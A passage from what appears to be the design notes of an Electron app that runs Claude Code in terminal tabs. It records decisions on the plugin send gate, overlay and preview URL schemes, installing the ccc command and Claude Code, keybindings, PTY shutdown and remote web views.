  event to plugins). `core` texts stay (the person started them) and a paste already being delivered is not undone.
- The send gate also refuses text starting with `/`, `!`, `#` or `&` (slash commands, bash mode,
  memory and background prompts could bypass a permission prompt).
- Plugin settings schemas may not use regexes (`pattern`, `patternProperties`): ReDoS in main.
- `ccc overlay --html` reads the file once in main and serves it from the privileged
  `cc-overlay://<overlayId>/` scheme; there is no one-shot protocol.
- A plugin's html overlay is served the same way (no port to the page yet).
- The settings screen is a renderer-drawn overlay below the overlay stack, not part of it.
- The hello plugin (`example.hello`) is not bundled in the packaged app: plugins are linked or installed from a
  folder, and hello is a template to link in dev (`electron-builder.yml`). Only the built-in
  browser, reviewer, editor, files and sessions (`plugins/browser`, `plugins/reviewer`, `plugins/editor`, `plugins/files`,
  `plugins/sessions`) ship, as bundled plugins.
- `ctx.cli.register` is host-local (no call to main); main routes by manifest. Plugin commands are
  listed by `ccc help` only inside a tab.
- The web view is also reachable at `cc-preview://<token>/…` only on its own partition session; a
  hostile page can still navigate the top level to http(s) with data in the URL (the CSP cannot
  stop that), so a preview folder should hold only what the page may see.
- Linux targets (AppImage, deb) are x64 only; mac builds arm64 only.
- The "Install ccc command" button only creates the `~/.local/bin/ccc` symlink; nothing in the
  app removes it again (`src/main/hooks/ccc-install.ts`).
  A start-up question offers the same install (`src/main/hooks/ccc-offer.ts`, `CccOfferDialog` in the
  renderer; main decides, the renderer only asks `ccc.offer` and draws it): only when nothing is at the
  path (an installed link needs nothing; a foreign file or other link is something the installer refuses to
  replace, so a Yes could only fail and the Settings row explains it), once per launch to the first project
  window that asks (a second window or a page reload never asks again), never when the link cannot be
  inspected, and never in a test run unless `CC_COCKPIT_CCC_OFFER=1` (itself honoured only in a test run).
  "Don't ask again" sets `cccOffer: false` in `app.json`; Settings > General > Command line >
  "Offer to install at start-up" turns it back on.
- Claude Code itself is never installed by the app (`src/main/hooks/claude-offer.ts`, `ClaudeOfferDialog`). At start the
  first view that may be asked (the desktop page; a server's first owner browser, never its hidden page or a guest)
  gets "Claude Code was not found" once per launch when `claude` is not on the PATH the tabs spawn with (`buildPtyEnv`
  over the login env, walked with `X_OK` and `isFile`, empty and relative entries skipped), before the ccc question
  (the renderer asks `ccc.offer` only after it, and main holds the ccc claim app-wide for the view the dialog went to,
  `ClaudeOffer.cccMayAsk`). It shows main's install command for the host's platform with Copy,
  the setup docs through `app.openExternal`, the other ways as text, and Install in a new tab: `claude.install` carries
  no text, main opens `createCommand` with its constant (login shell, `-l -i -c`, one argument) and `keepOpen`, so a
  clean exit keeps the tab, selects it in the clicking view only, and at its exit 0 captures the login env again and
  re-checks (a core notice, in-page to the window's browsers on a server). The button arms after about a second
  seen (ApprovalArm). Settings › General › Claude Code repeats the command, Copy and the button (or the PATH line).
  A Claude tab ending within `CLAUDE_FAST_EXIT_MS` (2 s) of its spawn while `claude` is not found brings one notice
  per launch pointing at Settings (`claudeTabFailureNotice`, same gate). `~/.local/bin/claude` present but off that
  PATH reads 'off-path': the dialog gives the PATH line, no install. Win32 has no tab spawn path, so no button there.
  Never in a test run unless `CC_COCKPIT_CLAUDE_OFFER=1`; there `CC_COCKPIT_CLAUDE_INSTALL_COMMAND` replaces what the
  tab runs (both honoured only in a test run; `claudeInstallOverride`). "Don't ask again" sets `claudeOffer: false`; Settings > General >
  Claude Code turns it back on.
- The keybinding editor refuses ctrl+c, ctrl+d and ctrl+z (they would be eaten from the terminal).
- "Cmd = Ctrl" on Linux is kept as decided: the defaults Cmd+T/W/B/J/O become Ctrl chords that
  Claude Code and readline also use, so on Linux they never reach the terminal until rebound.
  A Linux-specific default table (Ctrl+Shift, as terminal emulators do) is left for when the
  Linux build is actually tried; it cannot simply be Ctrl+Shift for everything, since Cmd+T and
  Cmd+Shift+T (and W, B) would collide.
- Closing a tab or window sends SIGHUP and, after 3 s, SIGKILL to a child still running
  (`PtyService.terminate`), as a dismissed terminal overlay does. A child that exits while its PTY
  is paused for flow control still delivers its tail: the node-pty backend polls the paused
  child and resumes once it is gone (`src/main/pty/exit-drain.ts`).
- Web access (remote views) has its own document, [design-web.md](design-web.md); v1 is implemented, and so is server mode (§9 there: the app on a machine with no display, or on a Mac in its login session with no window shown, used only from browsers). In short: a project
  window has several live views (the desktop's `webContents` and, with web access on, browser views over one WebSocket
  each); every event and port reaches them through `ViewRegistry` (`src/main/views/`), every IPC channel has a remote
  class (`REMOTE_CLASS`, `src/shared/ipc.ts`), the gateway lives in `src/main/web/` and the browser bridge in
  `src/renderer/web/`. Plugins do not change: a host's `ctx` calls carry an implicit origin view, and `ctx.panels.post`
  takes an optional `{ view }`.
